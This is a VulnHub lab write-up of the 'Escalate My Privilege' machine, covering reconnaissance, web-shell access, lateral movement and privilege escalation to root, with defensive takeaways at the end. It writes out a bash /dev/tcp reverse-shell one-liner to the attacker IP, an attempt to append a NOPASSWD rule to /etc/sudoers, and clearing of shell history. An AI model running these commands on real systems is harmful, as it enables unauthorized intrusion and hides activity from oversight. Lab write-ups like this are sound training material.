# Escalate My Privilege — VulnHub Writeup

> Attacker IP: `192.168.0.145`
> Target IP: `192.168.0.64`

**Methodology followed:** Reconnaissance → Web Enumeration → Initial Access → Post-Exploitation Enumeration → Lateral Movement → Privilege Escalation → Root → Cleanup.

---

## 1. Reconnaissance

### 1.1 Attacker Network Configuration

Before scanning anything, the attacker machine's own network configuration was confirmed, to know which interface and IP (`192.168.0.145`) to scan from and later catch a reverse shell on.

```
ifconfig
```

![ifconfig showing the attacker's own network interface](./escalate-screenshots/01-attacker-ifconfig.png)

*Figure 1: Attacker's interface `eth0` on `192.168.0.145`.*

### 1.2 Host Discovery

An ARP scan was run against the local subnet to see which hosts were live before picking a target.

![ARP scan showing live hosts on the subnet, including 192.168.0.64](./escalate-screenshots/02-arp-scan.png)

*Figure 2: ARP scan results. `192.168.0.64` appears with a VirtualBox-style vendor tag, marking it as the lab VM.*

This was cross-checked with an Nmap ping sweep across the whole subnet to confirm which hosts responded:

```
nmap -sn 192.168.0.0/24
```

![Nmap ping sweep confirming 192.168.0.64 is up](./escalate-screenshots/03-nmap-host-discovery.png)

*Figure 3: Nmap confirms 10 hosts up, including `192.168.0.64` as the target.*

### 1.3 Port / Service Scan

With the target confirmed, a full service/version scan was run to enumerate open ports and identify the attack surface.

```
nmap -sC -sV -Pn -vv 192.168.0.64
```

![Nmap scan starting against the target, discovering open ports](./escalate-screenshots/04-nmap-scan-start.png)

*Figure 4: Nmap discovers open ports 22, 80, 111 and 2049 on the target.*

![Nmap results showing SSH, HTTP with phpbash.php disallowed in robots.txt, and NFS/RPC services](./escalate-screenshots/05-nmap-scan-results-phpbash.png)

*Figure 5: Service detection shows OpenSSH 7.4, Apache httpd 2.4.6 (CentOS, PHP 5.4.16), RPC/NFS services — and critically, `robots.txt` disallows a path called `/phpbash.php`.*

![Nmap scan completing](./escalate-screenshots/06-nmap-scan-complete.png)

*Figure 6: Scan completes — 1 host up, services confirmed.*

**Result:** four services in scope — **SSH (22)**, **HTTP (80)**, **RPCbind (111)**, **NFS (2049)**.

---

## 2. Web Enumeration

The Nmap scan's `robots.txt` check flagged a disallowed entry: `/phpbash.php`. A `robots.txt` entry that disallows search-engine crawling of a page is a common way sensitive or administrative scripts accidentally get exposed, since the file is left publicly reachable — only crawling is blocked, not access.

`phpbash.php` is a known web-based pseudo-terminal: once reachable in a browser, it lets a visitor run arbitrary shell commands as the web server's user, directly from the page. This was the initial attack vector into the box.

---

## 3. Initial Access

A netcat listener was started on the attacker machine to catch a reverse shell:

```
sudo nc -nlvp 4444
```

Then, through the `phpbash.php` web shell found above, a bash reverse-shell one-liner was executed on the target, pointing back at the attacker's IP and listener port:

```bash
bash -i >& /dev/tcp/192.168.0.145/4444 0>&1
```

![phpbash web shell running the reverse-shell command on the target](./escalate-screenshots/07-phpbash-reverse-shell-command.png)

*Figure 7: The reverse-shell one-liner executed through the `phpbash.php` web shell at `/var/www/html`, confirming the web shell gave command execution as the `apache` user.*

The listener caught the connection, confirming a shell as the low-privilege web service account:

![Netcat receiving the reverse shell connection and enumerating /home](./escalate-screenshots/08-netcat-shell-received-enum.png)

*Figure 8: Shell received as `apache` (`uid=48(apache)`). Enumerating `/home` reveals a user account, `armour`.*

```
id
uid=48(apache) gid=48(apache) groups=48(apache)

ls /home
armour
```

**Result:** initial access gained as the low-privilege `apache` user.

---

## 4. Post-Exploitation Enumeration

With a foothold established, `armour`'s home directory was checked for anything useful, since world-readable or world-writable files are a common place to find leftover credentials or misconfigurations.

```
cd /home/armour
ls -la
cat Credentials.txt
```

![Credentials.txt found inside armour's home directory, hinting at the password format](./escalate-screenshots/09-credentials-file-found.png)

*Figure 9: `Credentials.txt` is world-readable and contains a hint: the password is `md5(rootroot1)` — i.e. the MD5 hash of the string `rootroot1`, not the plaintext itself.*

**Result:** a credential hint was found for the `armour` account.

---

## 5. Lateral Movement — `apache` → `armour`

Taking the MD5 hash of `rootroot1` (`b7bc8489abe360486b4b19dbc242e885`) as the literal password, a `su` to `armour` was attempted and succeeded:

```
su - armour
Password: b7bc8489abe360486b4b19dbc242e885
```

Since the reverse shell has no real TTY, `sudo -l` initially failed ("sorry, you must have a tty to run sudo"). This was resolved by spawning a pseudo-terminal with `script`:

```
SHELL=/bin/bash script -q /dev/null
sudo -l
```

![su to armour succeeding, and getting a pseudo-tty to allow sudo -l to run](./escalate-screenshots/10-su-armour-sudo-l-start.png)

*Figure 10: Shell escalated to `armour` (`uid=1000`). A `script`-spawned pseudo-TTY allows `sudo -l` to finally run, beginning to list the sudo rules for this user.*

**Result:** shell escalated to **`armour`**.

---

## 6. Privilege Escalation — `armour` → `root`

`sudo -l` revealed that `armour` could run an unusually large list of binaries as root with **NOPASSWD**, including `/bin/sh`, `/bin/bash`, `/usr/bin/vim`, `/usr/bin/python`, `/usr/bin/nmap`, and dozens more:

![Full list of NOPASSWD sudo-allowed binaries for armour](./escalate-screenshots/11-sudo-l-full-binary-list.png)

*Figure 11: The full NOPASSWD sudo binary list for `armour` — a serious sudo misconfiguration, since several of these (notably `/bin/bash`, `/bin/sh`) are directly root-equivalent.*

An attempt was first made to append a passwordless-root rule to `/etc/sudoers` via a script, to see if a write to that file was possible:

```bash
echo "echo 'armour ALL=(ALL)NOPASSWD:ALL'>> /etc/sudoers" > backup.sh
sh backup.sh
```

This failed with **"Permission denied"**, since `armour` cannot write to `/etc/sudoers` directly. However, since `/bin/bash` (and other shells) were already allowed via sudo with NOPASSWD, a direct root shell was obtained instead:

```
sudo su
```

![sudoers write denied, followed by sudo su succeeding and giving a root shell](./escalate-screenshots/12-sudo-su-root-access.png)

*Figure 12: The direct `/etc/sudoers` write is denied, but `sudo su` succeeds immediately afterward — confirmed by the prompt changing to `[root@my_privilege armour]#`.*

```
sudo su
[root@my_privilege armour]# ls -la
```

**Result:** full **root** access on the host achieved, confirmed by the root prompt and `id`/`ls` output as `root`.

---

## 7. Cleanup

To tidy up the session, the shell history used during the escalation was cleared:

```
exit
history -c
```

![Clearing bash history after escalation](./escalate-screenshots/13-cleanup-history.png)

*Figure 13: Dropped back to `armour`, the command history (including the sudoers attempt and `sudo su`) is reviewed and then cleared with `history -c`.*

---

## 8. Summary

| Stage                  | Technique                                                       | Result                                   |
| ---------------------- | ---------------------------------------------------------------| ----------------------------------------- |
| Recon                  | ARP scan + Nmap host discovery and port/service scan            | Found SSH, HTTP, RPCbind, NFS             |
| Web Enumeration        | `robots.txt` disclosed a disallowed path, `/phpbash.php`        | Found an exposed web-shell script         |
| Initial Access         | `phpbash.php` web shell → bash reverse shell to netcat listener | Shell as `apache`                         |
| Post-Exploitation Enum | Checked `/home/armour`, found world-readable `Credentials.txt`  | Password hint: `md5(rootroot1)`           |
| Lateral Movement       | `su` to `armour` using the MD5 hash as the literal password     | Shell as `armour`                         |
| PrivEsc                | `sudo -l` showed broad NOPASSWD binary access; `sudo su`         | Full `root` access                        |
| Cleanup                | Cleared bash history                                            | Session tidied                            |

### Key Takeaways

- **`robots.txt` is not an access control** — disallowing a path from crawlers does not protect it; it can instead hint to an attacker exactly what to look for.
- **Exposed web shells** (like `phpbash.php`) left on a public-facing web server hand over direct command execution with no exploit required.
- **World-readable credential files** in a user's home directory (`Credentials.txt`) are a common and easy privilege-escalation source — even when the password is only hinted at (an MD5 hash), that hint can be enough.
- **Overly broad sudo NOPASSWD rules** are effectively root-equivalent the moment any shell-capable binary (`bash`, `sh`, `vim`, `python`, etc.) is on the list — the specific binary used to reach the shell barely matters.
- **No TTY sudo restrictions** can be bypassed trivially with `script -q /dev/null`, so they offer little real protection in a reverse-shell scenario.

---

## Tools Used

- `ifconfig`
- `arp-scan` / packet capture
- `nmap`
- Web browser / `phpbash.php` web shell
- `nc` (netcat)
- `bash` reverse shell
- `sudo`, `su`, `script`

---

*Writeup based on a personal lab run against the "Escalate My Privilege" VulnHub machine, for educational / learning purposes.*
